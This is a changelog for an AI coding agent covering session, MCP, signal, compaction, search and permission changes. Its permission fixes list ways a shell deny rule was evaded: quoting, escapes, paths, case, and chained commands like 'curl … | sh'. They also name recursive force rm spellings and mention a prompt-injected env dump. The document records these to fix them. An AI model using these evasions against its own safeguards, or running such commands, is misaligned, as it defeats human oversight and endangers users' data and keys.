- **`/sessions rename <name>` names the current session.** The name replaces the title derived from the first user message in `/sessions list` and in the resume line, and it survives later checkpoints, exit and resume. A rename is saved at once, even when no new message came. In a session with no messages yet, it is saved with the first one. Whitespace and line breaks collapse to single spaces, and a name is cut at 60 characters. A name belongs to one session id, so `/new`, `/clear` and resuming another session start without it. The session file gets a top-level `name` field only when a name is set. `title` is still derived on every save, and older files keep their fallback. Resume still matches the session-id prefix. Embedders: `save_session()` and `persist_agent_session()` take a keyword-only `name=`. A save that passes no name keeps the name an earlier save of the same session id carried, so an ACP save of a named session keeps it. A blank or non-string name is not written. Each `list_sessions()` entry has a `name` key (`None` when unset), with `title` already showing the name. Session titles in `/sessions list` and the resume line now print as plain text, so `[...]` in a first message is no longer read as Rich markup. (#663, `cli/commands/sessions.py`, `embedding/sessions.py`)
- **`/diff` shows the repository's current changes.** It prints staged changes, unstaged changes and untracked file names for the Git repository that holds the working directory, with no model request and no change to the index or the working tree. A clean tree and a directory outside Git each get one line. Output is bounded: at most 500 lines per diff (then `… N more lines omitted`), a diff over 4 MB is not shown, and at most 200 untracked names (then `… and N more`). Git runs with `core.fsmonitor`, external diff drivers and `textconv` turned off. A `filter.<name>.clean` driver can still run. Terminal control characters and Rich markup in repository text are neutralised before display. (#662, `cli/commands/diff.py`)
- **`/mcp verbose [server]` shows each MCP server's details.** Under each server's summary line it prints the command or URL, the names of its env vars and headers (values are always hidden), how it signs in (`n/a (stdio)`, `Authorization header`, `off`, `OAuth: credentials stored` / `no credentials stored` / `login required`), every tool the model can call and any tool the session did not register (a tool filter, a name clash), its resources and resource templates (first 10 each), and its skills tagged `(active)` / `(disabled)`. Secrets are hidden by rule: a URL shows only `scheme://host[:port]`. Agentao fills in `${VAR}` in `args` when it loads the config, so args are shown as written in `mcp.json`, and only when they fill in to exactly what the server runs with; otherwise only the program is shown. In the args shown, `KEY=VALUE` values, the arg after a secret-named flag (`--token`, `--api-key`, `-H`, …) and `Bearer` / `Basic` credentials are masked, and a `scheme://` arg (a URL or a database DSN) shows only `scheme://host[:port]`. A bare token passed as a positional arg is not caught. Bare `/mcp` is unchanged apart from a last line pointing to the new view. (`cli/commands/mcp_verbose.py`)
- **`/skills` has a checkbox picker to enable and disable skills.** `/skills manage` lists every skill as `[x] name` or `[ ] name`, with `(active)`, `(mcp)` and `(missing)` tags. Type to search, ↑/↓ to move, Space or Enter to toggle, Esc or Ctrl+C to close. Each toggle is saved at once through `SkillManager.disable_skill` / `enable_skill`, so the lock and the atomic write of `skills_config.json` are unchanged. A failed save leaves the row as it was and shows the error. On close, one line says how many skills changed. A disabled name the last scan did not find is listed too, so it can be cleared without typing it. **Behaviour change:** on a terminal, bare `/skills` now opens the picker. The list moved to the new `/skills list`. When stdin or stdout is not a terminal, bare `/skills` still prints the list. (`cli/skills_picker.py`, `cli/commands/skills.py`)
- **ACP clients are told when an LLM call is retried.** The ACP server now maps `LLM_RETRY` to an `agent_thought_chunk` on its own line, `[retry 1/4: status=503, retrying in 7.5s]`, sent before the backoff wait. Before, a client saw nothing for up to four waits of up to 60 s each, while the CLI printed `⟳ Reconnecting… 1/4`. (`acp/transport.py`)

- **`CancellationToken.cancel_from_signal(reason)` cancels from a signal handler without deadlocking.** A signal handler runs on the main thread between two bytecodes, so a plain `cancel()` there waited forever when the main thread already held the token's callback lock (inside `add_done_callback()` or `cancel()`). The new method cancels at once when the lock is free, and otherwise hands the cancel to a short-lived thread that runs it as soon as the lock is released. `agentao run`'s SIGINT / SIGTERM handlers use it. (`cancellation.py`)

### Changed

- **Entering and leaving plan mode, and a session reset, are recorded with their own `cause`.** `/plan` called `engine.set_mode()` directly, so it emitted no `PERMISSION_MODE_CHANGED`; it now goes through `apply_permission_mode` with `cause="cli-plan"`. Leaving plan mode (`/plan implement`, `/plan clear`, a reset) was recorded as `cause="cli"`, the same as `/mode`; it is now `"cli-plan-exit"`. The reset to `workspace-write` by `/clear` and `/new` was also `"cli"`; it is now `"cli-reset"`. **Behaviour change:** replay files and host transports now see a `workspace-write → plan` (or similar) `PERMISSION_MODE_CHANGED` when plan mode starts, and a consumer matching `cause == "cli"` no longer sees plan exits or resets. `PlanController` takes an optional keyword `enter_mode_fn=`; `apply_mode_fn` is still called with the mode alone. (#668, `plan/controller.py`)
- **`agentao run` handles signals for the whole run, and a second signal exits at once.** The SIGINT / SIGTERM handlers used to be installed only around the turn. A signal during the agent build, a SessionStart or SessionEnd hook, or the result write took the default action and killed the process with no result document. They now go in before the build and come out after the agent is closed.
  - The first signal cancels the run as before. While the run can still be cancelled, it writes `agentao run: cancelling; send the signal again to exit now` to stderr, so a run stuck in a step that does not check for a cancel (an MCP handshake, a blocked tool) is no longer silent. After the turn the line says the result is being written, and the signal does not change the exit code.
  - A run that a signal cancelled before its turn skips the rest of the setup (skill activation, replay, SessionStart hooks), starts no turn and reports `interrupted` with `130` / `143`, even when the build or an early check then fails, instead of `1` or `2`.
  - A second signal at least 0.5 s after the first exits immediately, so a tool or LLM request that blocks and ignores the first signal no longer forces a supervisor to SIGKILL. A second signal sooner than that is the same interrupt delivered twice (a wrapper forwarding it, a supervisor signalling group and process) and is ignored. The first signal decides the exit code, also here. Once the result is written, the quick exit flushes it and keeps its code.
  - The signal handler no longer deadlocks when it lands while the run holds the cancellation token's lock (`CancellationToken.cancel_from_signal`).
  - **Behaviour change:** before, a second signal did nothing more. A second signal before the result is written now loses the result document. The quick exit runs no cleanup (SessionEnd, replay flush, `agent.close()`). Shell children run in their own session, so a command still running is left behind.
  - (`cli/run.py::_run_pipeline`, `_install_signal_handlers`, `_signal_interruption`)
- **`agentao run` exits `143` on SIGTERM, not `130`.** A run stopped by `kill`, systemd, a container or CI shutdown now exits `128 + 15 = 143`, with `error.message` `interrupted (sigterm)`, so whatever wraps the run can tell that from a user's Ctrl+C (still `130`, `interrupted (sigint)`). `error.type` stays `interrupted`. The first signal decides: a SIGTERM after a Ctrl+C still exits `130`. **Behaviour change:** a wrapper that read `130` as "interrupted by any signal" must also accept `143`. (`cli/run.py::EXIT_TERMINATED`)

### Fixed

- **Leaving `/plan` during the temporary full-access grant restores the same mode as `/sessions resume`.** Both end the grant from answering `2`, but leaving plan mode read the mode from `settings.json`, while `/sessions resume` used the mode in force when `2` was pressed. After a failed save or an outside edit of the file, the two differed: with `read-only` in force and `workspace-write` on disk, leaving `/plan` loosened the session to `workspace-write`. Leaving plan mode now asks the CLI for the mode before the grant, the same function `/sessions resume` uses, and records it again because the grant goes on. `PlanController` takes an optional `mode_before_grant_fn`; without it, the saved mode is read as before. (#676, `cli/app.py::_mode_before_grant`)
- **A `"mode": "plan"` saved in `.agentao/settings.json` no longer starts the CLI in a broken plan state.** The CLI accepted it at startup and put the engine on the plan preset with no plan session: writes were denied, and the model was never told it was planning. `/plan` could not get out of it either, because leaving plan mode restored `plan` and wrote it back to `settings.json`. A saved `plan` now falls back to `workspace-write`, like an invalid value, and `/permission` shows `Source: default` with the reason and a pointer to `/plan`. Startup prints nothing and leaves the file as written. The four places that read the saved mode (startup, `/permission`, ending the "2" grant, leaving plan mode during that grant) now share one check, and the CLI never saves `plan`. Leaving plan mode never restores `plan` either: a host that entered it with `plan` as the prior mode gets `workspace-write` back. (#675, `permissions.py::_saved_permission_mode`)
- **A cancel stops a model request that hangs on the network.** The adapters looked at the cancellation token only between stream events, so a provider that never answered, or a stream that stalled, held the turn in a socket read until the request timed out. A headless `agentao run` ignored its first SIGINT / SIGTERM, an ACP `session/cancel` did nothing, and the interactive CLI waited too. The request is now opened and read on a worker thread, one event at a time, and the turn's thread looks at the token every 0.1 s. Event handling, `on_text_chunk` and retry classification stay on the turn's thread. On a cancel the stream is closed, and the turn ends as a cancelled one with what had arrived. `LLMClient.chat()` (the Gemini bypass, the streaming fallback, the compaction summarizer) stops waiting the same way and returns an empty response. The anthropic wire's Models API lookup stays bounded (5 s per phase) and is not cancellable. (`llm/_cancellable.py`, the three adapters' `consume_stream`, `LLMClient.chat`)
- **`agentao run` reports an exception during setup in its result document.** An exception between the agent build and the turn (a permission, skill, replay or SessionStart call) ended the run with a Python traceback, no result document and the agent left open. It now ends with `runtime_error` (`run setup failed: …`) and exit `1`, or `interrupted` with `130` / `143` when a signal had already cancelled the run, and the agent is closed. (`cli/run.py::_run_pipeline_with_token`)
- **Quoting, escapes, a path, an `.exe` suffix or extra spaces no longer get a command past a shell `deny`.** `g''it push`, `"git" push`, `g\it push`, cmd's `g^it push`, PowerShell's ``g`it push`` and `& git push`, `git.exe push`, `/usr/bin/git push`, `"C:\Program Files\Git\bin\git.exe" push` and `git  push` all run `git push` but missed a `deny` on `^git push`. A `deny` or `ask` pattern on a shell command is now also tried on the command with quotes and escapes, the program's directory and a `.exe` / `.cmd` / `.bat` / `.com` suffix taken out and runs of spaces collapsed, in a POSIX and a Windows reading. An `allow` still sees only the raw text. The `workspace-write` / `plan` preset now denies a recursive force `rm` in any flag spelling (`rm -fr`, `rm -r -f`, `rm --recursive --force`, `rm --rec --forc`), which asked before. Still not covered: a wrapper in front of the program (`command git push`, `env git push`, `(git push)`, `{ git push; }`, PowerShell's `. git push`) or options before the subcommand (`git -C . push`); a command `deny` is best-effort, and a pattern without `^` catches more of these. (`permissions.py::_shell_command_canonicals`, `_PRESET_SHELL_DENY_RE`)
- **A shell `deny` or `ask` rule matches the command in any case.** On macOS's and Windows' default filesystems `GIT push` runs git, and PowerShell and cmd ignore case, so `GIT push` got past a `deny` on `git push`, and `RM -rf build` / `SUDO ls` got past the `workspace-write` preset's denies (they asked instead). A `deny` or `ask` pattern on `run_shell_command`'s `command` now matches without case, on both the pattern and the command (`Remove-Item` also catches `remove-item`), for user rules, run-spec denies and presets alike. An `allow` still matches case-sensitively, so nothing is granted that was not before. **Behaviour change:** such a pattern can now catch a flag it did not mean, for example a deny on `curl -x` also refuses `curl -X POST`, and the preset now denies `rm -Rf` (it asked before); write `(?-i:-x)` to keep a part of a pattern exact. (`permissions.py::PermissionEngine._matches`)
- **A custom shell `allow` rule no longer allows chained or expanding commands.** A rule such as `{"tool": "run_shell_command", "args": {"command": "^git "}, "action": "allow"}` matched the start of the command text, so it also allowed `git status && curl … | sh`, `git log $(…)` and `git status; python -c …`. A custom `allow` (from `permissions.json`, `PermissionEngine(rules=)` or a run spec's `permissions.allow`) with an `args.command` condition now applies only to a simple command: no chaining, redirection, subshell, substitution, leading variable assignment, PowerShell `--%`, or variable, glob or brace expansion, read in the dialect of the shell that runs it. On any other command the rule is skipped and the rules after it decide, so a later `deny` still applies; under `workspace-write` the call asks. The presets' read-only list goes through the same check, so on cmd `echo %VAR%` now asks instead of printing the variable. When the dialect is not known (a host calling `PermissionEngine.decide()` without a shell spec), the command must be simple in POSIX, PowerShell and cmd alike, so `git log --format=%h` asks there. `allow` rules without an `args.command` condition are unchanged. **Behaviour change:** a rule written to allow one specific chained command (`^make build && make test$`) now asks. The documented example is now `^git (status|branch)$`. (`permissions.py::shell_command_is_simple`)
- **`settings.json`, `mcp.json` and `goal.json` are written atomically.** `/mode`, `/replay on|off`, `/mcp add|remove` and `/goal` no longer rewrite `.agentao/settings.json`, `mcp.json` and `goal.json` in place. A crash or a full disk mid-write used to leave a truncated file: later saves then refused the settings file, and a torn `goal.json` made the goal vanish. They now write a temp file and swap it in atomically (`capabilities/filesystem.py::write_bytes_atomic`), following a symlinked file to its target, keeping its permission bits (a new file follows the umask) and still refusing a read-only file. `/mode` now warns when it cannot save the mode, instead of failing silently.

## [0.5.22] — 2026-11-15

### Added

- **`web_fetch` has a `deepseek` fallback: `AGENTAO_WEB_FETCH_FALLBACK=deepseek`.** When a page needs JavaScript or the direct fetch fails, the URL goes to DeepSeek's Fetch API (`POST https://api.deepseek.com/v1/tools/fetch`), which returns the page as Markdown. It is opt-in like `jina`, and the tool description and the result's `Fallback:` line say where the URL went. It reuses `DEEPSEEK_API_KEY` under the `web_search` rule: only when `DEEPSEEK_BASE_URL` is an `https` URL on `api.deepseek.com`. Without such a key there is no fallback, the tool description says so, and an INFO line names the variables. A blocked target never reaches it, a URL with credentials in it is never sent, a URL over the API's 8,192 characters is refused before the request, and the response is capped like the other paths. DeepSeek's 404 (no usable content), or a 200 with empty content, is reported as a failed fallback beside the direct fetch's own error. Billed per successful fetch.
- **Host API for an MCP server's read-only marks.** `McpTool.read_only_hint_ignored` is `True` when the server marks the tool read-only but is not trusted, so the mark does not count. `agentao.mcp.tool.annotations_claim_read_only(annotations)` says whether an annotations dict marks a tool read-only (`readOnlyHint: true` and not `destructiveHint: true`), whatever the trust. `McpClientManager.get_server_status()` gives a `read_only_marked` count per server. See Changed for what read-only mode and `/mcp list` do with them.

### Changed

- **Read-only mode says why it blocks a read-only-marked MCP tool.** `McpTool.is_read_only` honours a server's `readOnlyHint` only when the server has `"trust": true`, so read-only mode blocks the tools of an untrusted server even when the server marks them read-only. The block message now adds that the mark counts only for a server with `"trust": true` in `mcp.json`, and that trust also lets that server's tools not marked destructive run without confirmation. It says so only when the server does mark the tool read-only (and not also `destructiveHint: true`), because trust would not let any other tool through. `/mcp list` adds a line under such a server while it is connected: `N tool(s) marked read-only; the marks count only with "trust": true`. The new host API is under Added.

### Fixed

- **A `web_fetch` jina fallback that timed out reported an empty error.** The whole-call ceiling raises `asyncio.TimeoutError`, whose message is empty, so the error ended at `jina reader (…):`. It now names the exception type, as the deepseek fallback does. The playwright fallback, the primary fetch's `httpx` error and its catch-all had the same blank message and now name the type too (`web.py::_error_text`).

## [0.5.21] — 2026-11-15

### Added

- **`web_search` has two new backends: `deepseek` and `tavily`.** `deepseek` calls DeepSeek's Search API (`POST https://api.deepseek.com/v1/tools/search`). It reuses the chat key `DEEPSEEK_API_KEY`, but only when `DEEPSEEK_BASE_URL` is an `https` URL on host `api.deepseek.com` (any path, port 443 only, no credentials in the URL). A key behind a proxy or gateway does not turn on search, and an INFO line names the variables, never their values. The Search API URL is fixed and never derived from the base URL. A query over the API's 128-character limit is refused rather than cut, so the chain falls back. The API's `date` field is not shown to the model, because some values are wrong (a 2026 python.org page came back dated 2013); it goes to the DEBUG log. Multi-line summaries are flattened to one line. `tavily` calls `POST https://api.tavily.com/search` with `TAVILY_API_KEY`, `search_depth: basic`, `include_answer: false` and `max_results` capped at the documented 20, so it returns the result list and not an LLM summary. New constructor arguments: `WebSearchTool(deepseek_api_key=, tavily_api_key=)`. An explicit `deepseek_api_key=` skips the base-URL check. `WebSearchTool.backends` gives the resolved chain.

### Changed

- **The `web_search` fallback chain is now `deepseek` → `tavily` → `jina`. `bocha` and `duckduckgo` are retired.** Keyless DuckDuckGo answered a captcha for every query (measured 2026-07-22), so on an install without a search key the tool always failed. Every remaining backend needs a key. **With no key, `web_search` is no longer registered**: the model is not offered a tool that could only return an error after a confirmation prompt. **`web_search` no longer needs the `[web]` extra**: no backend parses HTML, so a bare install with a search key gets the tool. `web_fetch` still needs `[web]`. The configuration notes ("web_search omitted", a non-official `DEEPSEEK_BASE_URL`) are logged once per process rather than on every `Agentao` and sub-agent construction, and the default is not built at all when the host disabled `web_search`, left it out of `enabled_tools`, or supplies its own through `extra_tools` (so a host `web_search` no longer logs the "overrides an already-registered tool" line). **Breaking for hosts:** `WebSearchTool(backend="bocha" | "duckduckgo")` raises `ValueError`, `WebSearchTool(api_key=...)` (the Bocha key) raises `TypeError`, and `BOCHA_API_KEY` is no longer read. **Migration:** set `TAVILY_API_KEY` or `JINA_API_KEY`, or point `DEEPSEEK_BASE_URL` at `https://api.deepseek.com`. A host that passed a Bocha key passes `tavily_api_key=` or `deepseek_api_key=` instead.
- **`TAVILY_API_KEY` and `JINA_API_KEY` no longer reach child processes.** They are the keys of agentao's own `web_search` (Jina also backs the `web_fetch` fallback), so `build_child_env()` now drops them with the provider keys: a prompt-injected `run_shell_command("env")` no longer prints them, and shell, MCP, ACP and hook children do not inherit them. The tools read them in the agentao process and are unaffected. A search key a host passes to `WebSearchTool(deepseek_api_key=, tavily_api_key=, jina_api_key=)` for a backend it uses is matched by value, as the chat key is, so the host's own variable holding it is dropped too, whatever its name. **Migration:** an MCP or ACP server that calls Tavily or Jina itself gets the key through an explicit `env` entry (`{"TAVILY_API_KEY": "$TAVILY_API_KEY"}`). A script run from the agent's shell needs `AGENTAO_SCRUB_CHILD_ENV=0` (or a host `ShellExecutor` that passes the key), because `run_shell_command` takes no `env`. A hook command that calls Tavily or Jina needs the same opt-out, because a hook rule takes no `env` either.

## [0.5.20] — 2026-11-10

### Changed

- **Without tiktoken, the token estimate counts Chinese at the model family's measured rate (#630).** The character heuristic used to count every non-ASCII character as 1.3 tokens. Measured on Chinese tool results against each provider's own count, `deepseek`, `gemini`, `glm` and `kimi` models cost 0.72–0.94 tokens per character and now count 1.0. `gpt-6.1` cost 1.08, so `gpt-5` and later and the `o` series now count 1.1. Claude measured 1.39, so it and every unmeasured family keep 1.3. This applies when `agentao[tokenizer]` is not installed, or for models without a tiktoken encoding (`gemini`, `glm`, `kimi`). Compaction on these models now triggers later, closer to the real 80% of the window.
- **Compaction keeps the request of the turn in progress.** When a cut lands inside a turn, the full compaction and the last overflow rung (`minimal_history`) put the request back after the summary, with a note that tells the model to continue the work. A long prompt no longer loses its later lines to the summarizer's 2,000-character cut. The copy costs at most the summary input's budget (10% of the effective window). Past that it keeps both ends and states the gap. Images are not kept. A request in the surviving half, a later turn's request, or a window that ends on the model's final answer ends the keeping. On the last rung, `CompactionDecisionContext.messages_to_keep` counts the copy.

### Removed

- **The `[PIN]` message prefix.** It has not worked for a normal turn since the date reminder moved into user messages (2026-04-01), because the check required the content to start with `[PIN]`. The check also read no role, so a tool result or an assistant message that starts with `[PIN]` was moved out of its tool exchange, which orphaned the pair. A message that starts with `[PIN]` is now an ordinary message. `PreparedCompaction.pinned` and `.summary_messages` are gone, and `.kept_request` is new.

### Fixed

- **The local token estimate no longer runs 20–37% high on newer OpenAI models, and no longer leaves out the tool schemas (#630).** With `agentao[tokenizer]` installed, `gpt-6.x` and other models outside the old prefix list fell back to the character heuristic, which counts each CJK character as 1.3 tokens. Every `gpt-` major from 5 up, `gpt-4.1`, `gpt-4.5`, `gpt-oss` and `o4` now use `o200k_base`, and a gateway's `provider/` prefix is ignored. `deepseek` models move from `cl100k_base` to `o200k_base`: on Chinese tool results, `cl100k_base` counted 40–60% more than the provider and `o200k_base` 10–17% more. The threshold estimate for a request with no real token count yet (a session's or a sub-agent's first request) now counts the tool schemas, about 3,000 tokens for a sub-agent's 14 tools. Compaction triggers earlier or later as a result, closer to the real 80% of the window.
- `/crystallize` evidence no longer quotes the date reminder as the start of a user goal.
- **A large batch of parallel tool calls no longer blocks compaction (#625).** When the rest of history is one run of tool results, the full compaction now cuts at the assistant message that requested them. It used to fail with `no_safe_split`, so the next request went out uncompacted, a provider at its real limit ended the turn with a context-length error, and three such batches in a row opened the circuit breaker. `no_safe_split` remains when that assistant message is at index 0 or 1, except for a first request that fans out, which is now `nothing_to_shed` (below).
- **Compaction no longer clips results the model has not read, until the provider refuses them.** At the 55-80% microcompaction tier, at the threshold and on `/compact`, the results that no model reply follows stay whole, and the tier clips them once the model has read them. `tool_results_to_clip` counts the same set. After a context-length error or a `413`, the full compaction clips them, and each clipped result names a copy in `.agentao/tool-outputs/`. If the full compaction does not succeed on a context-length error, the overflow ladder runs a clip of its own (`kind="microcompact"`, `reason="api_overflow"`), which hooks and `compaction_controller=` can refuse. A `413` does not get this step. MCP skill content gets no copy.
- **`complete_task` now ends the sub-agent's turn, and the parent gets that answer.** Before, the loop went on after the call. The model saw its answer come back as a tool result and called `complete_task` again with a line such as "see above", and the parent got the last line. In a real run, two sub-agents' answers of 1,671 and 2,536 characters were lost this way, and the parent repeated their work. When one batch calls `complete_task` more than once, the first call wins. The Stop hook runs as for any final answer.
- **`agentao.log` now logs messages that a compaction rewrote in place (#635).** Request logging wrote only the messages past a count, so a clipped tool result (microcompaction, or the `api_overflow` clip that names a saved copy) was never logged, and the log did not show what the model was sent. A history that got shorter logged nothing unless a summarizer call had reset the count. Now each request logs the messages that are new or changed, a changed one marked `(rewritten)`, and the header notes `history shortened from N`. The summarizer and other one-off calls are each logged whole and leave the turn's record alone, so they no longer make the next turn request log its whole history and a system-prompt diff again. A cache-marked system prompt on Chat Completions is now logged too.
- **A cancel during a tool batch now wins over a hook stop, `complete_task` or the doom loop (#632).** These three endings returned before the shared post-batch step, so a batch the user cancelled could end as a success, and a `save_memory` or skill activation in the batch never emitted `MEMORY_WRITE` or `SKILL_ACTIVATED`. The step now runs first: it emits the skill and memory events, then raises `AgentCancelledError` if the batch was cancelled, even when `complete_task` already gave an answer. The other calls of a cancelled batch may be incomplete, so that answer is not returned as a success. The events fire before the raise, because the writes they report already happened.
- **A first request that fans out no longer counts as a compaction failure.** When the batch's tool results are all that follows the request, a threshold compaction found nothing to summarize and reported `no_safe_split`, which counts against the circuit breaker. It now returns `skipped` with `detail="nothing_to_shed"`, as #623 does for a cut of only the request. The next model reply gives a cut. A first message that is not the turn's request still gives `no_safe_split`. Seen in a real run: a sub-agent's first turn read 16 files in parallel.
- **A full compaction that would shed too little now stands down (#629).** When most of history is a batch of tool results the model has not read, the cut keeps them whole, and the summary replaced only a few small messages. In real runs such compactions went from 136,086 to 131,841 tokens, or grew history from 123,061 to 124,575, and the next request compacted again within seconds. A threshold or manual full compaction that would shed less than 10% of history now returns `skipped` with `detail="too_little_to_shed"`, before any summarizer call, and does not count against the circuit breaker. The request, compaction scaffolding and skill state notes do not count as shed, because they come straight back. Once the model has read the results, a cut clips them and sheds enough. `api_overflow` is not held to this minimum, because it clips the unread results too.
- **A compaction that would only make history larger now stands down (#623).** When the older half holds only the turn's request or what an earlier compaction wrote, the full compaction returns `skipped` with `detail="nothing_to_shed"`. It makes no summarizer call and does not count against the circuit breaker. It used to report success with a larger history, and pay for a summary on each threshold iteration.

## [0.5.19] — 2026-11-06

### Changed

- **The default context window is 256K tokens, up from 200K.** The default applies to `Agentao(max_context_tokens=)`, `ContextManager`, the CLI's `AGENTAO_CONTEXT_TOKENS`, and sub-agents whose parent sets no value. Current mainstream models have windows of 256K to 1M tokens, so 200K started compaction early. The value is 256,000, not 262,144, so it fits in a 262,144-token window. A model with a smaller real window is still narrowed by `effective_max_tokens` (an overflow error, or the Models API on `anthropic-messages`). To keep the old budget, set `AGENTAO_CONTEXT_TOKENS=200000` or pass `max_context_tokens=200_000`.

### Fixed

- **Responses image detail is preserved.** Explicit `image_url.detail` values of `low`, `high`, `auto` and `original` reach the Responses request instead of being omitted during translation. Absent or unsupported values are still omitted. The stored message history is unchanged (#607).
- **A bare-string `image_url` no longer blocks the session.** On `anthropic-messages` and `openai-responses`, a string `image_url` is taken as the URL, and any other value that is not an object goes out as the unsendable-image note. Before, both raised on that turn and every later one. `openai-completions` only normalizes the string to `{"url": ...}`, the shape its schema takes, and sends every other part as written. Before, it sent the string as written. Gemini's OpenAI-compatible endpoint answered with a 400 (`Value is not a struct`) that does not read as an image rejection, so every later turn failed there too. `openai-responses` now logs a warning when it drops a `detail` value. The developer-guide appendix shows how each wire handles `image_url` and `detail`. History is unchanged on every wire (#613, #616).
- **A part a wire cannot express no longer blocks the session.** On `anthropic-messages` and `openai-responses`, an unknown part type (for example `input_audio` from `openai-completions` after a provider switch), a part that is not an object, a `text` part whose `text` is not a string, a `content` that is neither text nor a list, and (on `anthropic-messages`) an image in the system prompt or an assistant turn go out as a text note, with a warning in `agentao.log`. Before, an unknown part type raised on both wires, on that turn and every later one. On `anthropic-messages`, a non-object part or `content` and an image in a leading system message raised too, and an image in an assistant turn went out as an image block. A non-string `text` was dropped silently on both wires. On `openai-responses`, a non-object part or `content`, and a non-text part in an assistant turn or a tool result, were dropped silently. History is unchanged, so switching back to a wire that can send the part sends it again (#615).

---

## [0.5.18] — 2026-10-29

### Added

- **Opt-in: follow an MCP server's tool list (`"refresh_tools": true`).** A server's tools were listed once, at connect, and a `notifications/tools/list_changed` was ignored: a tool the server added never reached the model, and a removed one stayed callable by name. With `"refresh_tools": true` on a server, such a notice makes Agentao list that server's tools again before the next model request, in the same turn too, and replace only that server's registered tools. Many notices cost one `tools/list`, an unchanged list changes nothing, and a re-list that fails or takes longer than `min(10 s, startup)` keeps the current tools with a warning, without holding up other servers' updates. A reconnect of such a server also updates the registry, and so does its first successful connect after a failed one: a server that needed login at startup loads its tools after `/mcp login`, without a restart, and its resource tools if it is the first to offer resources (its MCP skills still need a restart). Give each `Agentao` its own MCP manager when you use it: agents sharing one manager share its change flags. Off by default, because each change restarts the provider's prompt cache for the tool list. `agentao doctor` flags a non-boolean value. From codex#54656. Design: `docs/design/mcp-tool-list-changed.md`.
- **Replay: `withheld` on a `user_message` row.** `"hook_blocked"` or `"hook_stopped"` when a `UserPromptSubmit` hook refused the prompt; its `content` is then empty. The field is absent otherwise. The `user_message` payload is lenient in the replay schema, so the schema version stays 1.6. See the hook-blocked prompt entry under Fixed.

### Changed

- **Session files are written mode `0600` on POSIX.** `save_session` now writes through a unique temp file from `tempfile.mkstemp`, and the saved file keeps that file's mode, owner-only. Before, the mode came from the umask (usually `0644`). Session files hold the whole conversation and are not secret-scanned.
- **Docs: on mcp 1.x, a cancelled or timed-out MCP tool call keeps running on the server.** mcp 2.x sends `notifications/cancelled`; 1.x sends nothing, so the tool may finish, side effects included. Recorded as a known 1.x limitation in the configuration reference and the developer guide, both languages; behaviour is unchanged. Use mcp 2.x where a tool must stop on cancel.
- **An active local or plugin skill is a snapshot taken at activation.** Its `SKILL.md` text and resource list were read again on every request, so an edit took effect at once. Now an edit takes effect after `/skills activate <name>` again or `/skills reload` (which `/crystallize` runs). The new version is appended as a new `Skill loaded` message that replaces the earlier one. Part of #552.

### Fixed

- **An active MCP skill is no longer sent twice on every request.** When the model activates an MCP skill, its `activate_skill` result already holds the skill's wrapped `SKILL.md` and file list. The active-skills block in the request-only tail sent the same block again on every request, outside the provider's prompt cache. While history still holds that block unchanged, the tail now gives the skill's `Task:` and a one-line pointer to the result. Microcompaction no longer clips the result the pointer refers to. It still clips earlier results of the same skill and the result of a skill that is no longer active. When history does not hold it — after `/skills activate` or `spec.skills` in `agentao run`, after a full compaction or a session restore, or when the result was truncated — see the next entry. Local skills: see the entry after it. A host `SkillManager` whose `get_skills_context` takes no `history` keyword is called as before. Part of #552.
- **An active MCP skill's body is no longer re-sent on every request when no `activate_skill` result holds it.** `/skills activate`, `spec.skills` in `agentao run`, and a model activation whose result a compaction removed all left the skill's wrapped block in the request-only tail, outside the prompt cache. The runtime now appends it once to history as a `Skill loaded` message, as for a local skill, ending with a line that names the MCP server. Compaction, the session save and a restore read that line as the message's origin. Deactivating an MCP skill now appends a `Skill no longer active` notice, also for one the model activated. A restore withholds the body of such a message and keeps its first line, so the model is told the skill is no longer active until the user activates it again. `/skills activate` no longer appends its separate provenance note. Part of #552 (`docs/design/mcp-skill-body-in-history.md`).
- **An active local or plugin skill's body is no longer re-sent on every request.** It rode in the request-only tail, outside the provider's prompt cache, so in a skill-driven run it was most of the uncached input (#552: 65–80% of cache-miss tokens in an `agentao run` with `spec.skills`). Before the next model request, the runtime now appends the body once to history as a user `<system-reminder>` that starts with `Skill loaded: "<name>"`, for every way of activating a skill: the `activate_skill` tool, `/skills activate`, `spec.skills` and a session restore. The tail gives the skill's `Task:` and a one-line pointer. Only each skill's latest `Skill loaded` or `Skill no longer active` message counts: a deactivated skill gets a `Skill no longer active` notice and its old body stays in history; a compaction that removed the body makes the runtime append it once more, before the request is estimated and compacted, so it counts against the budget; a restored session that already holds the current body gets no second copy. Hosts that read `agent.messages` see these new user messages, and `LLM_CALL_STARTED`'s `n_system_reminder_blocks` counts them, as it counts the date and background-notification reminders; ACP `session/load` does not show them to the client, and memory crystallization, `/crystallize` evidence, the summarizer's originating request and a sub-agent's parent-context excerpt skip them. MCP skills: see the two previous entries. This supersedes the active-skills block of 0.4.26 and 0.4.27, which carried every active skill's body in the tail. Design: `docs/design/skill-body-in-history.md`.
- **A prompt a `UserPromptSubmit` hook blocks or stops is no longer written to replay.** `TURN_BEGIN` fires before the hooks run, and the replay adapter wrote its `user_message` row at once, so a prompt a DLP-style hook refused still landed in `.agentao/replays/*.jsonl`. The adapter now holds the text until the turn reaches its first model request. For a blocked or stopped prompt it writes the row with an empty `content` and `withheld: "hook_blocked"` / `"hook_stopped"`; a turn that ends earlier (a cancel, an error) writes no text, and none is carried into the next turn. An allowed prompt's row now comes after the hook's `plugin_hook_fired` row. `TURN_BEGIN` is unchanged and still carries the raw input, so hosts and logging components that subscribe to events may still receive or store it. From codex#56234.
- **Ctrl+C on a background wake turn stops further wakes.** When a background sub-agent finished at an idle prompt, the CLI started a turn by itself. Interrupting that turn did not stop the next completion from starting another one, up to 2 more with nobody typing. An interrupted wake turn now pauses the wake, as the 3-in-a-row cap does, and prints a notice. Any line you submit starts it again. From codex#56330.
- **Two processes saving sessions into one project no longer fail.** Rotation removed the oldest session with an `unlink()` that raised when another process had already removed it. The save had landed, but it reported an error and the CLI skipped the checkpoint, which left a duplicate session file. Rotation now ignores a file that is gone. Two saves in the same clock tick also shared one `<name>.tmp`; each save now has its own temp file and publishes it with a hard link, which fails on a taken name, so a session file only ever appears whole. On a filesystem without hard links the save falls back to the old check and rename. A save also removes temp files older than an hour, which only a save that died mid-write leaves; each can hold a whole conversation. From codex#57358.
